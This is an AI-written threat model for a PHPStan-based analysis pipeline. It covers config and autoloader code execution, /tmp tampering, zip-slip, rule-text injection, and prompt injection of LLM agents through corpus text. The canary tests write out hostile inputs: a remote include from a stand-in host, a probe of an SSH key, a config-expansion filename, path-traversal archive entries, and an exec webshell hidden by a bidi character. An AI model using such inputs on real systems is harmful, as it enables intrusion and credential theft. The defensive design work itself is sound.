# Threat model 1: PHP map (Gate 2)

sf-threat-model, 2026-11-11, on 02-architecture.md at ba04052 (verdict MODELED). That agent has no write tool, so the main agent saved its returned result here, unchanged. Its proposed C31–C39 are adopted in 02-architecture.md; C40 (transferred risk) is the user's.

**MODELED.** All eight boundaries (BPH1–BPH8) are covered. Each threat has a concrete mitigation and a verification property. The draft adopts these mitigations only in part, through C17, C21–C26 and C28. **Six blocking findings must become C-rows before Gate 2 is approved.** The proposed rows are C31–C39, with C40 for the transferred risk.
1. **TPH1, Critical. Corpus or package code can run inside PHPStan.**
   - C28 says "never a corpus's `phpstan.neon`" but gives no mechanism. With no `-c`, PHPStan finds `phpstan.neon` or `phpstan.dist.neon` in the cwd, and FreshRSS ships `phpstan.dist.neon`. PHPStan's launcher also loads a Composer autoloader found from the cwd (`vendor/autoload.php`, and `composer.json` `vendor-dir`, which for Cacti is `include/vendor/autoload.php`).
   - C28 also forbids `bootstrapFiles`, yet our own extension needs one to load. That is a contradiction to fix. Proposed C31.
2. **TPH2, High. Nothing pins the php.ini, the environment or temporary files on a shared machine.** Open routes: `PHPRC`, `PHP_INI_SCAN_DIR`, Homebrew's `conf.d` (`auto_prepend_file`, `zend_extension`), and PHPStan's default `tmpDir`. Once the environment is scrubbed, that `tmpDir` falls back to the world-writable `/tmp`, and it holds a compiled container that PHPStan `require`s. PHPStan's parallel workers also listen on a localhost TCP socket. Proposed C32.
3. **TPH3, High. PHPStan's file access has no jail.** `scanDirectories` walks directories and may follow symlinks, and include-path checks stat corpus strings (`ftp://`, `phar://`, absolute paths). There is nothing like js-map C23 for PHP. Proposed C33 (`open_basedir`, explicit file lists, `allow_url_fopen=0`).
4. **TPH4, High. Nothing says what makes a resolved name a built-in.**
   - Cacti's Symfony polyfills declare built-in names, and a corpus can declare `class PDO`.
   - Host extensions can back a name through runtime reflection.
   - Ids spelled from call text (`EXEC()`, `PHP://INPUT`, `php://filter/read=…`) break C25's closed surface or put corpus text into ids.

   Proposed C34.
5. **TPH5, High. C28's lock and extraction rules are incomplete.**
   - Extraction refuses only links and exec bits: nothing about `..`, absolute paths, duplicates, case-folding or size caps.
   - The allowed hosts are not named, and `api.github.com` zipballs redirect to `codeload.github.com`.
   - Nothing says how the lock is made from Cacti's own `composer.lock`, and no tool package names are refused.

   Proposed C35.
6. **TPH6, High. Fact text can rewrite overlay rules.** A PHP receiver with an upper-case name such as `$DB`, written into a pattern, becomes a metavariable that matches every receiver (probe-1 §2). PHP identifiers also allow any byte from 0x80 to 0xff. C26 reuses the JS predicate, which is the wrong one for PHP. Proposed C36.

The two Medium threats are TPH7 (fail closed, C37) and TPH8 (text shown to readers, C38). C39 makes all of these hold for any repository the tools are pointed at. The transferred risks, listed at the end, need your explicit approval.

---

## Scope
- **Read:** `docs/plans/php-map/02-architecture.md` (C3, C6–C8, C11, C14–C30, Program behavior, Fit, Flow, Constraints, External) and `01-product.md` (C1–C13).
- **Evidence:** `repository-structure.md` §1–§9, `research-1.md` §1–§4, `probe-1.md` (all of it, including §2, §3 and §8) and `corpus-candidates.md`.
- **Precedents:** js-map `02-architecture.md` (C22–C30), js-map `threat-model-1.md` and `threat-model-4.md`, express-map `02-architecture.md` (C14–C22) and `threat-model-1.md`, java-map `threat-model-1.md`.
- **Spot reads to confirm the evidence:**
  - `tools/compose.py:195-211`: output escaping applies by JS extension only.
  - `tools/corpus.py:150-214`: `refused_name` refuses non-UTF-8 names, unprintable names and a leading `#`. It does not refuse `%`, `@`, quotes or a leading `-`.
  - `tools/jsdeps.py:1-80`: the URL is derived, and tool names are refused.
- **Not done:** no source analysis of proposed code, nothing run, nothing read under `../opengrep`, SMTC not used.
- **Gate 1:** `.gate-1-review.json` is sealed with QA verdict READY. Gate 1 approval itself is taken from the packet.

## Actors
- **Untrusted:** the FreshRSS and Cacti upstreams; the publishers of Cacti's 62 runtime packages at their `reference` commits; the author of any repository the tools are pointed at.
- **Pinned, partly trusted:**
  - PHPStan's release asset `phpstan.phar` 2.3.5, with the phpstorm-stubs `f690ff36…`, php-8-stubs and BetterReflection it bundles;
  - Homebrew `php` 8.5.12;
  - GitHub's archive service;
  - php-src at the RC and GA tags;
  - the Opengrep bundled rules at `f0a382de`.
- **Trusted:** you; the committed locks, supplements and `phpstan.neon` once reviewed.
- **Trusted but open to injection:** humans and LLM agents reading the TSV, records and `source-sink` output.
- **Other local users** on the shared machine.

## Entry points
- **E1, corpus source:** `.php` and `.phtml` files (C28); file names; symlinks; `.phar` files; `phpstan.neon`, `phpstan.dist.neon` (FreshRSS) and `.phpstan.neon` (Cacti); `composer.json` (`vendor-dir`, `autoload`, `config.platform.php`); a committed `vendor/autoload.php`. FreshRSS's committed `lib/` is in this set.
- **E2:** Cacti's `composer.lock`, a JSON file in which every `shasum` is empty (`corpus-candidates.md`).
- **E3:** the zipball bytes from `api.github.com` and `codeload.github.com`: entry names, modes, sizes, polyfill stubs, `composer-plugin` packages, `extra.phpstan`.
- **E4:** `phpstan.phar` and the stubs inside it.
- **E5:** php-src source files read for the supplements (C18, C22).
- **E6, host and shared machine:** `PHPRC`, `PHP_INI_SCAN_DIR`, the Homebrew `php.ini` and `conf.d`, `TMPDIR` and `/tmp`, localhost ports, `brew upgrade`.
- **E7:** the bundled-rule git blobs (C30).

## Boundaries
| ID | Boundary | What crosses |
|---|---|---|
| BPH1 | corpus + deps → PHPStan on Homebrew PHP | Untrusted files, and the configs and autoloaders PHPStan may discover |
| BPH2 | `composer.lock` → reviewed lock; zipballs → `phpdeps.py` → deps directory | URLs, names, archive entries |
| BPH3 | host environment, ini and `/tmp` → every `php` process | Preloads, extensions, temporary code, sockets |
| BPH4 | `phpstan.phar` → surface builder and oracle | The completeness universe and the oracle's ids |
| BPH5 | php-src → supplements → surface → generated rule text | URL strings in regexes and ids |
| BPH6 | oracle TSV (`#fact` lines, sites) → `overlay_php.py` → engine rule text, and → `recall.py` | Corpus names in patterns, `paths:` and scores |
| BPH7 | corpus → engine → `feed.py`, `compose.py`, `floor.py` → readers and agents | Names, paths, hit lines |
| BPH8 | bundled rules → cross-check | Third-party YAML |

## Assets
- **A1:** code execution and credentials on your host.
- **A2:** recall integrity (C5 (2)).
- **A3:** surface integrity and the claim of 0 unreviewed.
- **A4:** anchor and `source-sink` integrity, and the trust readers place in them.
- **A5:** confidentiality of host files.
- **A6:** `make regress-php` completing.

## Threats (8 shown)

**TPH1: corpus or package code runs inside PHPStan.** Critical; A1, A5. Boundary BPH1. Tier: decision + structural.
- **Threat.**
  - If `-c` is ever omitted, PHPStan auto-loads `phpstan.neon`, `phpstan.neon.dist` or `phpstan.dist.neon` from the cwd. FreshRSS ships `phpstan.dist.neon`. Its `includes` and `bootstrapFiles` then run.
  - PHPStan's launcher `require`s a Composer autoloader that it finds:
    - in `<cwd>/vendor/autoload.php`;
    - through the cwd's `composer.json` `vendor-dir` (for Cacti, `include/vendor/autoload.php`, where its own PHPStan bootstrap looks);
    - relative to the phar's own location.
  - Loading that autoloader runs `autoload.files`, such as polyfill `bootstrap.php`. It also makes the autoloadable `PHPStan\ExtensionInstaller\GeneratedConfig` load third-party extension neons, which can carry bootstrap code.
  - If a generated neon or the CLI carries corpus file paths, a path holding `%…%` (NEON parameter expansion, `%env.*%`), `@`, quotes or a leading `-` can inject configuration or options. `corpus.py` does not refuse these characters.
  - C28's "no `bootstrapFiles`" cannot hold, because our extension's classes must be loaded somehow.
- **Impact.** Arbitrary code runs as you during every oracle run.
- **Mitigation.** Partly C28 and Constraints ("Untrusted corpora"). **Proposed C31:**
  - Every PHPStan run is `<pinned php> <C32 ini> <pinned phar> analyse -c <absolute path of our committed neon> --error-format=<ours>`.
  - The cwd is a fresh, empty, 0700 per-run directory. It is never the corpus, the deps directory or the repository root.
  - Before launch, assert that the cwd, the phar's directory and its two parents hold no `vendor/`, `autoload.php` or `composer.json`.
  - The neon is static: no `includes`, no `%env.*%`, exactly one `bootstrapFiles` entry. That entry is ours, `tools/oracle/php/bootstrap.php` by absolute path, and loads only our extension. **This amends C28's "no `bootstrapFiles`".**
  - The file lists of C33 reach PHPStan as absolute paths through one emitter. That emitter quotes NEON, escapes `%`, and refuses any path holding `%`, `@`, a quote, a control character or a leading `-`.
  - No Composer autoloader and no `GeneratedConfig` is ever loaded. `phpstan/extension-installer` and `composer-plugin` packages are refused (C35).
- **Verification.** No corpus- or dependency-supplied PHP file is ever executed.
  - Canary corpus: `phpstan.neon` and `phpstan.dist.neon` with `bootstrapFiles: [marker.php]`; `vendor/autoload.php` and `include/vendor/autoload.php` that write a marker; a `composer.json` with `vendor-dir: include/vendor` and `autoload.files`; a deps tree holding a `GeneratedConfig.php`; a file named `%env.HOME%.php`.
  - Expected: no marker appears, the `%` file is refused and counted, and the oracle output is byte-identical to a run without the canaries.
- **Evidence.** C28; Constraints line 72; `corpus-candidates.md` (FreshRSS `phpstan.dist.neon`, Cacti's bootstrap loads `include/vendor/autoload.php`); `research-1.md` §4 (PHPStan reads `config.platform.php` from the last `composer.json` it finds, so it does read corpus files); `corpus.py:150-156`.

**TPH2: the host environment, ini and shared machine reach the `php` process.** High; A1, A2. Boundary BPH3. Tier: decision + structural.
- **Threat.**
  - `PHPRC`, `PHP_INI_SCAN_DIR`, Homebrew's `php.ini` and `conf.d` can set `auto_prepend_file`, `extension=`/`zend_extension=` (xdebug, which also triggers xdebug-handler to restart PHP with a temporary ini file), `allow_url_fopen` and `memory_limit`.
  - Scrubbing the environment as js-map C27 does clears `TMPDIR`, so `sys_get_temp_dir()` and PHPStan's default `tmpDir` fall back to the world-writable `/tmp/phpstan`. PHPStan keeps a compiled DI container (PHP that it `require`s) and a result cache there. Another local user can plant code there, or poison the cache so that stale analysis is reused across corpora.
  - PHPStan's parallel mode starts worker processes that connect to a TCP server on 127.0.0.1. A local process can connect to that server.
  - `brew upgrade` (8.5.13RC1 already exists) or a `php` taken from `PATH` changes the runtime.
  - The phar's sha256 is checked by `make php-tool`, but C17 does not say it is checked before every run.
- **Impact.** Code execution or tampered oracle output.
- **Mitigation.** Partly C17 (version and fingerprint). **Proposed C32:**
  - Every `php` process starts through `env -i` with an allowlist: the absolute Cellar `bin` path, a scratch `HOME`, `LANG`, and `TMPDIR` set to the per-run private directory.
  - The process refuses to start when `PHPRC`, a non-empty `PHP_INI_SCAN_DIR`, or `XDEBUG_*` is set.
  - Ini comes from `-n` plus fixed `-d` flags, or from a committed ini with `PHP_INI_SCAN_DIR` set empty; Gate 3 measures which extensions PHPStan needs. The settings are:
    - empty `auto_prepend_file` and `auto_append_file`;
    - no extension beyond the fingerprinted set;
    - `allow_url_fopen=0` and `allow_url_include=0`;
    - `phar.readonly=1`;
    - a fixed `memory_limit`.
  - PHPStan's `tmpDir` is the per-run directory, created fresh and deleted afterwards, so no result cache is ever reused.
  - Analysis runs in-process, with no worker processes and no socket. This is measured at Gate 3: `--debug`, or the parameter that actually disables workers.
  - The fingerprint covers the resolved binary's sha256, its version and its `-m` extension list. It and the phar's sha256 are checked before every oracle and surface run, not only by `php-tool`.
- **Verification.**
  - With `PHPRC=/canary` or `PHP_INI_SCAN_DIR=/canary` set, every entry point refuses to start.
  - No oracle run creates or reads anything under `/tmp`, and no oracle run opens a listening socket (checked with `lsof` during a run).
  - A `php` other than the pinned binary, or a phar whose sha256 differs, prints no numbers.
- **Evidence.** C17; Flow 1; `research-1.md` §1 (8.5.13RC1); js-map C27, which is the precedent this extends.

**TPH3: PHPStan's file access has no jail.** High; A5, A2. Boundary BPH1. Tier: structural.
- **Threat.**
  - C28 passes dependencies as `scanDirectories`. PHPStan's file finder walks those directories and may follow symlinks. FreshRSS's `lib/` and any tree in another repository can hold committed symlinks (mode 120000) pointing at `~` or `/`. `corpus.py` refuses symlinks only among the files it lists.
  - PHPStan rules that check include paths stat corpus constant strings. `include 'ftp://…'` then reaches the network unless `allow_url_fopen=0`. `include '<home>/.ssh/id_ed25519'` probes existence, and the result can surface in diagnostics.
  - A `.phar` file, or a `phar://` include string, makes PHP open a corpus phar. On 8.5 this no longer auto-unserializes phar metadata (a PHP 8.0 change).
  - Host paths and their contents can reach the TSV and the stats.
- **Impact.** Host files are disclosed, and outside files change the oracle's types.
- **Mitigation.** Partly C28 (files exactly as `corpus.py files` lists them). **Proposed C33:**
  - Set `open_basedir` to {the corpus root, its deps directory, the phar, `tools/oracle/php`, the per-run directory}. Gate 3 measures that PHPStan runs under it; if it cannot, the plan stops for you.
  - The analysed files are exactly `corpus.py files`.
  - Scanned inputs come either as explicit `scanFiles` lists or as `scanDirectories` over trees asserted link-free: phpdeps-extracted trees, which are link-free by construction (C35), and corpus subtrees whose `git ls-files -s` modes show no 120000 entry. No `.phar` file is ever an input.
  - Our neon enables only our collectors plus the minimum PHPStan needs; rules that stat include paths are off.
  - Every TSV path must resolve under the corpus root, else exit 2. The stats keep diagnostic identifiers and positions only, never message text.
- **Verification.** Every path PHPStan opened lies under an allowed root.
  - Canary: a symlink in `lib/` pointing at `$HOME`; `include 'ftp://canary.invalid/x'`; `include '<absolute path outside>'`; a `.phar` file plus `include 'phar://…'`.
  - Expected: no read outside the roots, no DNS or connection to `canary.invalid`, and no outside path or content in the TSV or stats.
- **Evidence.** C28 ("dependencies are given as `scanDirectories`"); `repository-structure.md` §5; js-map C23 and java-map TJ8, the precedents this extends.

**TPH4: fabricated, shadowed or corpus-spelled built-in sites.** High; A2, A3, A6. Boundaries BPH1, BPH4. Tier: structural.
- **Threat.**
  - Nothing says how the extension decides that a resolved declaration is a built-in. Matching by name lets non-built-in declarations count:
    - Cacti's Symfony polyfills declare global built-in names, in `Resources/stubs/*.php` (`Attribute`, `ValueError`, …) and in conditional `bootstrap*.php` functions (`mb_*`, `str_contains`), all scanned as dependencies;
    - a corpus can declare `namespace { class PDO { function query(){} } }`;
    - a dependency can ship `jetbrains/phpstorm-stubs` itself.
  - Any of these can win resolution over the pinned stubs. The result is fabricated sites, or built-in sites lost from the denominator.
  - A name that no kept stub backs can be resolved through runtime reflection of an extension loaded into Homebrew PHP. The oracle then depends on the host's extensions.
  - Ids spelled from call text (`EXEC()`, `$db->QUERY()`, `PHP://INPUT`, `php://filter/read=…/resource=x`) are not surface ids, so C25's closed surface exits 3. Worse, they carry corpus text into ids.
  - The surface builder reads stubs from the phar. If it ever `include`d a stub, or took the expected stubs commit from the network, the pin would be bypassed.
- **Impact.** Recall that is wrong in either direction, a corpus that can abort recall, and a surface that drifts.
- **Mitigation.** Partly C21 (the same stubs by construction) and C25 (closed surface, `#phpstan` header). **Proposed C34:**
  - A site is emitted only when the resolved declaration is internal and its source file is a phpstorm-stubs file inside the pinned phar, under a kept extension directory.
  - `<ext>` comes from that path through a fixed table. Never by name.
  - The id is spelled from the stub declaration's canonical name, never from the call text.
  - A stream id is the supplement's canonical URL, picked by a case-insensitive longest-prefix match against the supplement list, never the corpus string.
  - A corpus or dependency declaration of a surface name is `#count shadowed` (already in `COUNTED`), never a site.
  - A name backed by runtime reflection with no stub is `#count runtime-reflection`.
  - `phpdeps.py` refuses `phpstan/*`, `jetbrains/phpstorm-stubs`, `nikic/php-parser`, `ondrejmirtes/better-reflection`, `roave/better-reflection` and `phpstan/php-8-stubs`, as `TOOL_NAMES` does in `jsdeps.py`.
  - The surface builder parses stubs statically and never `include`s or evaluates one. It validates each phar entry name (no `..`, no absolute path). The expected stubs commit `f690ff36…` is a committed constant.
- **Verification.**
  - Every emitted site's declaration file is a kept stub inside the pinned phar.
  - Canary: a corpus `class PDO` with `query`; a dependency polyfill `function str_contains`; `EXEC($x)`; `file_get_contents('PHP://INPUT')`; `fopen('php://filter/read=x/resource=y')`.
  - Expected: no `PDO.PDO.query` site from the corpus class; `shadowed` increments; the ids are `standard.exec`, `stream.php://input` and `stream.php://filter`; recall exits 0.
- **Evidence.** C21, C22, C25; Program behavior Failures 1 and 4; `research-1.md` §4 (BetterReflection's stubber; `uri` is missing from `CORE_EXTENSIONS`); `corpus-candidates.md` (Cacti's 12 `symfony/*` packages); js-map C24 and java-map TJ4, the precedents this extends.

**TPH5: the Cacti dependency supply chain and extraction.** High; A1 (through zip-slip), A2, A6. Boundary BPH2. Tier: decision + structural + manual.
- **Threat.**
  - **Extraction.** C28 refuses links and exec bits only. A zipball entry can still use `../`, an absolute path, a backslash, a duplicate name, or a name that collides with another after case-folding or NFC normalisation (APFS is case- and normalisation-insensitive). It can also be a decompression bomb. A write outside the deps directory, for example to `~/.zshrc`, is code execution.
  - **Hosts and redirects.**
    - The allowed hosts are not named. `api.github.com/…/zipball/<sha>` redirects to `codeload.github.com`, which js-map C26's "no cross-host redirect" would refuse. The fix will be improvised unless it is decided now.
    - Unauthenticated requests to `api.github.com` are rate-limited, which invites adding a GitHub token. A token that follows the redirect, or sits in `.netrc`, leaks.
  - **Lock production.** Nothing says how the lock is made. Cacti's `composer.lock` is corpus-controlled JSON that can hold:
    - `packages-dev` (72 packages, phpstan among them);
    - `path`, `git` or `artifact` dists;
    - URLs to other hosts;
    - names with `..`;
    - `composer-plugin` packages.
  - **Hash pin.** The sha256 is trust-on-first-use over zip bytes that GitHub generates on the fly. A regenerated archive breaks the fetch, which fails closed.
  - **Location.** If the deps were extracted into the corpus (`include/vendor`), PHPStan would find them through TPH1's autoloader search.
- **Impact.** Host compromise, poisoned types, or no regress run.
- **Mitigation.** Partly C17 and C28 (reviewed lock, https from allowed hosts, no Composer, no scripts; `check-lock`, `fetch`, `verify` and `digest` as in `jsdeps.py`). **Proposed C35:**
  - **Lock production.** The lock is made once per pin, by hand, from `composer.lock`'s `packages` only, read with `json.load` under a size cap, and reviewed.
  - **Lock lines.** A line is `<name> <version> <url> <sha256>`:
    - the name matches Composer's name pattern, and directory names are derived from it;
    - the version is strict;
    - the URL is exactly `https://api.github.com/repos/<owner>/<repo>/zipball/<ref>`, where `<ref>` is 40 hex characters equal to `dist.reference`;
    - `dist.type` must be `zip`;
    - `composer-plugin` packages, `phpstan/extension-installer` and C34's names are refused.
  - **Fetch.**
    - Over https from `api.github.com`, with exactly one redirect, to `codeload.github.com`.
    - No credentials are ever sent: no token, no `.netrc`, no git credential helper.
    - Each archive goes to a temporary file, is hash-checked, then renamed.
    - The zip's single top-level directory must end with `<ref>[:7]`.
  - **Extraction.**
    - Refuse `..`, absolute paths, backslashes, symlink and device mode bits, and duplicates after NFC normalisation and case-folding.
    - Cap the size per file, in total, and as a compression ratio.
    - Write files 0644.
  - **The deps directory.**
    - It is `.php-deps/<corpus>`, outside `corpus/` and gitignored.
    - It is replaced only on full success and verified against a per-file manifest.
    - Its digest must match before and after `make regress-php`, under an EXIT trap, as `Makefile:360-364` does for Java.
- **Verification.**
  - Canary zip with `../x`, `/tmp/x`, a symlink entry, `A.php` beside `a.php`, and a 1 GB entry: refused before any byte is written outside the deps directory.
  - A lock line with a `path` dist, another host, `packages-dev` or `phpstan/extension-installer`: refused by `check-lock`.
  - A 302 to any host other than codeload: refused.
  - No request carries an `Authorization` header.
  - The deps directory's digest is unchanged across a regress run.
- **Evidence.** C17, C28; External ("GitHub zipballs through a reviewed lock"); `corpus-candidates.md` (every `dist` is a GitHub zipball with an empty `shasum`; Cacti has 62 runtime and 72 dev packages; Cacti's bootstrap uses `include/vendor`); `repository-structure.md` §5; js-map C22 and C26, the precedents this extends.

**TPH6: text reaches rule text (overlay facts, stream URLs, the TSV).** High; A2, A4. Boundaries BPH5, BPH6. Tier: structural.
- **Threat.**
  - **Upper-case receivers.** C26 builds overlay rules "on `overlay_javascript.py`'s model". In a PHP pattern, `$` followed by an upper-case name is a metavariable (probe-1 §2: `$DB`, `$GLOBALS`). An overlay rule for receiver `$DB` written as `$DB->query(...)` therefore matches every receiver in the file, and each one gets `PDO.query`'s labels. This is TJS24's problem, made concrete for PHP.
  - **Identifier bytes.** PHP identifiers allow any byte from 0x80 to 0xff, and names can be dynamic (`$this->{'a b'}`, `${'x'}`). The JS `IDENT` and `RESERVED` lists are the wrong predicate: `$this`, `self::`, `static::` and `parent::` each need a decision. If the builder exits 2 on a name it cannot write, one non-ASCII name in any file aborts the overlay (TJS25).
  - **Paths.** A file named `[id].php` or `{a,b}.php` widens the overlay rule's `paths:` (TJS26).
  - **Namespace patterns.** C24 bans `namespace $N` patterns in the map's rules, but the overlay generates rules too. One such pattern zeroes every rule on a file with a global `namespace {}` block (probe-1 §3).
  - **Stream URLs.** URL text from the supplements enters regexes. The `.` in `compress.zlib://` is a regex metacharacter.
  - **The TSV.** If the TSV is PHPStan's stdout, or its error formatter, then error messages quoting corpus strings with newlines can forge `#fact` or site lines.
- **Impact.** Wrong-meaning points across whole files that recall cannot see ("Recall cannot see a wrong label"). Silent zeroes. A forged overlay.
- **Mitigation.** Partly C23 (rule-id encoder), C24 (no `namespace $N` in the map's rules) and C26 (`tsv-sha256`, exit 2 on a forged fact line). **Proposed C36:**
  - A fact name passes a PHP predicate before the oracle prints it: ASCII `[A-Za-z_][A-Za-z0-9_]*` segments joined by `->`, at most 8 segments and 256 bytes, `$this` allowed only at the head, `self`, `static` and `parent` refused. Any other name becomes `#count fact-name-skipped`, joins the PHP `COUNTED` set, and the run does not abort.
  - Every receiver is matched as `$V` (or a chain) plus a `metavariable-regex` of `^` + `re.escape(name)` + `$`, never written literally.
  - Rules are written only through the YAML dumper, and the output reloads to the same rule count.
  - `paths:` refuses glob characters. A root-level file gets the top-level-directory excludes. A fact's file must have a `#file` line. An empty overlay exits non-zero. These are js-map C111 (7), named explicitly for PHP.
  - No overlay rule contains a `namespace` pattern; this extends C24.
  - The generator `re.escape`s supplement URLs inside its `(?i)` regex. `validate.py` refuses a stream name that does not match `^[a-z][a-z0-9.+-]*://[A-Za-z0-9/._-]*$`.
  - The TSV is written by our extension through one writer, to its own file. The writer refuses tab, CR, LF and control characters in any field. PHPStan's own output goes to a stats file that keeps identifiers and positions only.
- **Verification.**
  - Fixture with a fact for `$DB` in a file that also has `$other->query()`: exactly one overlay point, on `$DB`.
  - A `$café->query()` fact: one `fact-name-skipped`, exit 0.
  - A fact for `[id].php`: no point in `i.php`.
  - `compress.zlib://` matches neither `compressXzlib://` nor any other string.
  - A corpus string holding `\n#fact` appears in no TSV line.
- **Evidence.** C23, C24, C26; `probe-1.md` §2 ("a PHP variable whose name is upper case cannot be written literally in a pattern") and §3 (the namespace-pattern failure); js-map `threat-model-4.md` TJS24–TJS26 and TJS29.

**TPH7: the measurement fails open.** Medium; A2, A6. Boundaries BPH1, BPH6, BPH7. Tier: structural.
- **Threat.**
  - **Lost files.** PHPStan reports parse errors and "internal errors" per file, then continues. A file it skips, or analyses only partly, removes sites from the denominator and inflates recall.
  - **Partial output.** A crash, a `memory_limit` exit or a timeout can leave a partial TSV.
  - **Stale cache.** A result cache reused from another corpus or another stubs version gives stale sites.
  - **Scope.** If `#file` lines differ from `corpus.py files`, or sites come from scanned dependency files, the scope moves.
  - **Engine.** The engine's `PartialParsing` (probe-1 §8 on `final readonly class`) or its `name_of_ids` failure gives 0 points for a file with only a warning.
  - **Complexity.** An attacker can supply deeply nested or huge files.
- **Impact.** A recall number published over a shrunken or wrong base.
- **Mitigation.** Partly C25 (`#file`, `#count`, header) and Failures. **Proposed C37:**
  - The oracle runs under `tools/limit.py --seconds` with the fixed `memory_limit` of C32. Its TSV goes to a temporary file renamed only on exit 0.
  - `#count error-file` and `#count internal-error` are emitted per file. On the pinned corpora a non-zero count fails `regress-php`.
  - The `#file` set equals `corpus.py files`, minus counted error files; sites are emitted only for those files (express-map C21's root-only rule).
  - The result cache is never reused (C32).
  - `feed.py` counts the engine's per-file `errors` and prints them beside recall.
  - A scan timeout exits 1, never with a partial count.
- **Verification.**
  - Every published recall line comes from an oracle and a scan that both exited 0 within their limits, with error-file and internal-error counts of 0.
  - A killed run leaves no TSV and no TOTAL line.
  - A fixture with a syntax-error file and a `final readonly class` file shows both counts.
- **Evidence.** C25, C29; Program behavior Failures; `probe-1.md` §8; java-map TJ6 and js-map C29, the precedents this extends.

**TPH8: corpus text reaches readers and agents.** Medium; A4. Boundary BPH7. Tier: structural + manual.
- **Threat.**
  - PHP identifiers allow bytes 0x80–0xff, so function, class and method names can carry U+202E and other bidi or format characters. Paths can too, within what `corpus.py` allows.
  - `compose.py`'s `shown()` escapes JS and TS paths only (`compose.py:208-211`), and js-map C28 is scoped the same way. PHP names and paths therefore print raw, in Trojan-Source style.
  - Hit lines and comments can address LLM agents doing "read every hit".
  - The `<file>` pseudo-function of C27 must stay unforgeable. PHP cannot spell `<`, but an engine-supplied name should still be checked.
- **Impact.** Misread or hidden `source-sink` functions; agents following injected text.
- **Mitigation.** None for PHP yet. **Proposed C38:**
  - `feed.py` names and `compose.py` `shown()` apply the C56 escaping (Cc, Cf, Cs, Zl, Zp → `\uXXXX`) and the name cap to `.php` and `.phtml` too. Other languages' output stays byte-identical, as C29 requires.
  - A name starting with `<` that did not come from C27 is prefixed.
  - `floor.py` and `compose.py` print ids, `file:line` and names only.
  - Every agent packet marks corpus-derived text as data, never instructions.
- **Verification.** Canary `function a‮b() { exec($_GET['x']); }`: no output line holds a raw bidi or control code point, and Go, Python, Java and JS output is byte-identical.
- **Evidence.** C27, C29; `repository-structure.md` §6; `compose.py:195-211`; js-map C28.

## Decisions to record
- **C31 (TPH1):** a fixed launch line and our own neon; a private empty cwd; no autoloader discovery; exactly one bootstrap, ours. **This amends C28's "no `bootstrapFiles`".** Paths reach PHPStan through a quoting emitter.
- **C32 (TPH2):** the `env -i` allowlist and refused variables; fixed ini; a per-run private `tmpDir` and no reused cache; analysis in-process; the binary, extension and phar fingerprints checked before every run. Extends C17.
- **C33 (TPH3):** an `open_basedir` jail measured at Gate 3; explicit or link-free scan inputs; `allow_url_fopen=0`; no rules that stat include paths; every TSV path inside the root. Amends C28's `scanDirectories`.
- **C34 (TPH4):** membership by stub origin; canonical ids; `shadowed` and `runtime-reflection` counts; refused tool package names; static stub reading; the stubs commit as a committed constant. Sharpens C25.
- **C35 (TPH5):** lock production and line format; the host and redirect allowlist; no credentials; safe extraction; deps directory outside `corpus/`; a digest trap around regress. Extends C28.
- **C36 (TPH6):** a PHP fact predicate and skip count; receivers only through escaped regexes; js-map C111 (7) named for PHP; no `namespace` pattern in overlay rules; escaped URLs; our own TSV writer. Sharpens C24 and C26.
- **C37 (TPH7):** fail closed; error-file and internal-error counts fatal on the pinned corpora; root-only sites; engine errors counted.
- **C38 (TPH8):** PHP output escaping and data-not-instructions packets. Extends js-map C28 to PHP.
- **C39:** C31–C38 hold for any repository the tools are pointed at, as js-map C30 does.

## Transferred risks (they need your explicit approval; proposed C40; owner: you; not yet approved)
- **PHPStan's `phpstan.phar` 2.3.5** as published on GitHub when its sha256 is taken. It runs as code under your account and supplies the surface: phpstorm-stubs `f690ff36…`, php-8-stubs 0.4.43, BetterReflection.
  - Bound: one reviewed pin. You could also check the release's `phpstan.phar.asc` GPG signature against a recorded key fingerprint at pin time.
- **Homebrew `php` 8.5.12**, pinned by fingerprint (C17, C32).
- **GitHub's archive service and the publishers of Cacti's 62 runtime packages** at their `reference` commits, when the review takes each sha256. Composer's `shasum` is empty, so there is no independent hash.
  - Bound: no package code runs (C31, C35), PHPStan reads nothing outside its jail (C33), and the lock is reviewed once.
- **php-src source files** at the RC tag and later the `php-8.6.0` tag, read for the supplements. Bound: sha256-pinned and reviewed (C18, C22), re-pinned before classification (C14).
- **Already accepted elsewhere and unchanged:** macOS does not enforce `--mem-mb`, and a same-user local attacker can race the `verify` step against the oracle's read.

## Limitations
- **Not tested here.** These PHPStan and PHP behaviours come from general knowledge:
  - the launcher's autoloader search: cwd, `vendor-dir`, and relative to the phar;
  - config auto-discovery names;
  - `GeneratedConfig` loading;
  - parallel workers on a localhost TCP socket, and which flag disables them;
  - the default `tmpDir`, and the container being PHP that is `require`d;
  - Finder following symlinks;
  - include-path existence checks;
  - which declaration wins between a scanned polyfill and the stubs;
  - the runtime-reflection fallback;
  - PHPStan running under `open_basedir` and `-n`;
  - phar metadata not being unserialized in PHP 8.

  The canaries settle each one, and the mitigations hold either way, except `open_basedir` compatibility, which C33 sends back to you if it fails.
- **Not opened:** Cacti's `composer.json` (whose `vendor-dir` is inferred from its bootstrap), its `composer.lock` (for plugins, path dists and polyfills), and whether either corpus commits a symlink, a `.phar` or `vendor/autoload.php`.
- Gate 1 approval is taken from the packet. The QA review is sealed READY.
- No receipt path was named, so no receipt was written. I have no write tool, so the main agent saves this as `docs/plans/php-map/evidence/threat-model-1.md`.

## Omitted: 6, all low
1. **BPH8, the cross-check.** C30 as written: express-map C20's pinned-blob reader, `safe_load` and caps. Residual: the PHP name reader's regexes run over capped third-party text.
2. **Engine file extensions.** `.tpl` is parsed as PHP and `.inc` is skipped. C28 covers this: the engine and the oracle get only `corpus.py files`.
3. **Test-path evasion.** A file named `*Test.php` or placed under `tests/` drops its points from compose on other repositories (C27). This is a known limit to document, not a gate.
4. **The `phpstan.phar` download host.** `github.com` redirects to the release-asset host. Name it in C35's allowlist, with the same no-credentials rule.
5. **The supplements' php-src fetch.** It is covered by the sha256 pins (C18, C22) and by the rebuild before classification (C14).
6. **Floor text.** `phpcs:ignore` justification text is never printed, only `file:line` (C20, C38).

Relevant files:
- <repo>/docs/plans/php-map/02-architecture.md
- <repo>/docs/plans/php-map/evidence/probe-1.md
- <repo>/docs/plans/php-map/evidence/corpus-candidates.md
- <repo>/docs/plans/php-map/evidence/research-1.md
- <repo>/docs/plans/php-map/evidence/repository-structure.md
- <repo>/tools/compose.py
- <repo>/tools/corpus.py
- <repo>/tools/jsdeps.py
